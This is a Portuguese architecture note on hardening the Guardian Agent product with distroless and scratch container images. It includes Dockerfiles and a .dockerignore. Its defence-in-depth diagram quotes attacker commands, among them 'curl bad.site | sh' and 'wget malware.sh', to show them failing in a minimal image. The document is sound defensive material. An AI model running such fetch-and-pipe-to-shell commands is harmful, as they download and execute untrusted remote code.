---
codex: Guardian Agent Enterprise
volume: "Vol_11_Technical_Grimoire"
volume_title: "Grimório Técnico"
chapter_id: "Ch_83f24e_DISTROLESS_CONTAINERS"
original_path: "Project_Documentations/04_Architecture/03_technology/DISTROLESS_CONTAINERS.md"
migration_date: "2026-01-31"
---

# Distroless Containers

> *From 📖 Grimório Técnico | Source: `Project_Documentations/04_Architecture/03_technology/DISTROLESS_CONTAINERS.md`*

---

# 🐳 Distroless Containers

> **Imagens de Container Ultra-Seguras e Leves**

O Guardian Agent usa containers **Distroless** - imagens que contêm apenas a aplicação e runtime, sem shell, package managers ou utilitários de sistema.

---

## 🎯 Por que Distroless?

| Característica | Imagem Padrão | Distroless |
|----------------|---------------|------------|
| **Shell** | ✅ /bin/sh, /bin/bash | ❌ Não existe |
| **Package Manager** | ✅ apt, apk | ❌ Não existe |
| **Utilitários** | ✅ ls, grep, curl | ❌ Não existem |
| **Superfície de Ataque** | 🔴 Grande | 🟢 Mínima |
| **Tamanho** | ~900MB | ~60MB |

---

## 🛡️ Defesa em Profundidade

Se um hacker conseguir RCE (Remote Code Execution):

```
┌─────────────────────────────────────────────────────────────┐
│                    ATAQUE BLOQUEADO                          │
├─────────────────────────────────────────────────────────────┤
│                                                              │
│  Hacker tenta: wget malware.sh                              │
│  Resultado:    ❌ wget: command not found                   │
│                                                              │
│  Hacker tenta: curl bad.site | sh                           │
│  Resultado:    ❌ curl: command not found                   │
│                   ❌ sh: command not found                   │
│                                                              │
│  Hacker tenta: python -c "import os; os.system('ls')"       │
│  Resultado:    ❌ ls: command not found                     │
│                                                              │
└─────────────────────────────────────────────────────────────┘
```

---

## 🐍 Dockerfile Python (Multi-stage)

```dockerfile
# -----------------------------------------------------------
# ESTÁGIO 1: Builder (Imagem completa para compilação)
# -----------------------------------------------------------
FROM python:3.11-slim-bookworm AS builder

ENV PYTHONDONTWRITEBYTECODE=1
ENV PYTHONUNBUFFERED=1

WORKDIR /app

# Instala dependências de compilação
RUN apt-get update && \
    apt-get install -y --no-install-recommends gcc && \
    rm -rf /var/lib/apt/lists/*

# Cria Virtual Environment
RUN python -m venv /opt/venv
ENV PATH="/opt/venv/bin:$PATH"

# Instala dependências
COPY requirements.txt .
RUN pip install --no-cache-dir --upgrade pip && \
    pip install --no-cache-dir -r requirements.txt

# -----------------------------------------------------------
# ESTÁGIO 2: Runtime (Distroless - Blindado)
# -----------------------------------------------------------
FROM gcr.io/distroless/python3-debian12

LABEL maintainer="Guardian Agent Team"

# Copia Virtual Environment do builder
COPY --from=builder /opt/venv /opt/venv

# Copia código fonte
COPY ./src /app

WORKDIR /app

ENV PATH="/opt/venv/bin:$PATH"
ENV PYTHONPATH="/opt/venv/lib/python3.11/site-packages"

# Roda como usuário não-root
USER nonroot:nonroot

# Entrypoint explícito (sem shell!)
ENTRYPOINT ["/opt/venv/bin/python", "main.py"]
```

---

## 🔵 Dockerfile Go (Scratch)

```dockerfile
# -----------------------------------------------------------
# ESTÁGIO 1: Builder
# -----------------------------------------------------------
FROM golang:1.21-alpine AS builder

WORKDIR /app

COPY go.mod go.sum ./
RUN go mod download

COPY . .

# Build estático (sem dependências de libc)
RUN CGO_ENABLED=0 GOOS=linux go build -a -ldflags='-w -s' -o guardian-cli .

# -----------------------------------------------------------
# ESTÁGIO 2: Scratch (Ainda mais minimalista que Distroless)
# -----------------------------------------------------------
FROM scratch

# Copia certificados CA para HTTPS
COPY --from=builder /etc/ssl/certs/ca-certificates.crt /etc/ssl/certs/

# Copia binário
COPY --from=builder /app/guardian-cli /guardian-cli

# Roda como usuário 65534 (nobody)
USER 65534:65534

ENTRYPOINT ["/guardian-cli"]
```

---

## 📏 Comparação de Tamanhos

| Imagem Base | Tamanho |
|-------------|---------|
| `python:3.11` | ~900MB |
| `python:3.11-slim` | ~120MB |
| `gcr.io/distroless/python3` | ~50MB |
| `golang:1.21` | ~800MB |
| `scratch` (Go binário) | ~10MB |

---

## 🔧 .dockerignore (Obrigatório)

```
__pycache__
*.pyc
.git
.github
.env              # CRÍTICO: Nunca copie .env
venv/
tests/
docker-compose.yml
Dockerfile
README.md
*.log
```

---

## 🐛 Debug Mode (Apenas Dev/Staging)

```dockerfile
# Para debugging, use a versão com busybox
FROM gcr.io/distroless/python3-debian12:debug

# Agora você pode:
# docker exec -it container /busybox sh
```

---

## 🔗 Referências

- [K8S_SECURITY_DEPLOYMENT.md](./K8S_SECURITY_DEPLOYMENT.md)
- `ALM_DEVSECOPS_STRATEGY.md`

---

*Atualizado: 2026-01-02 | Release 06*
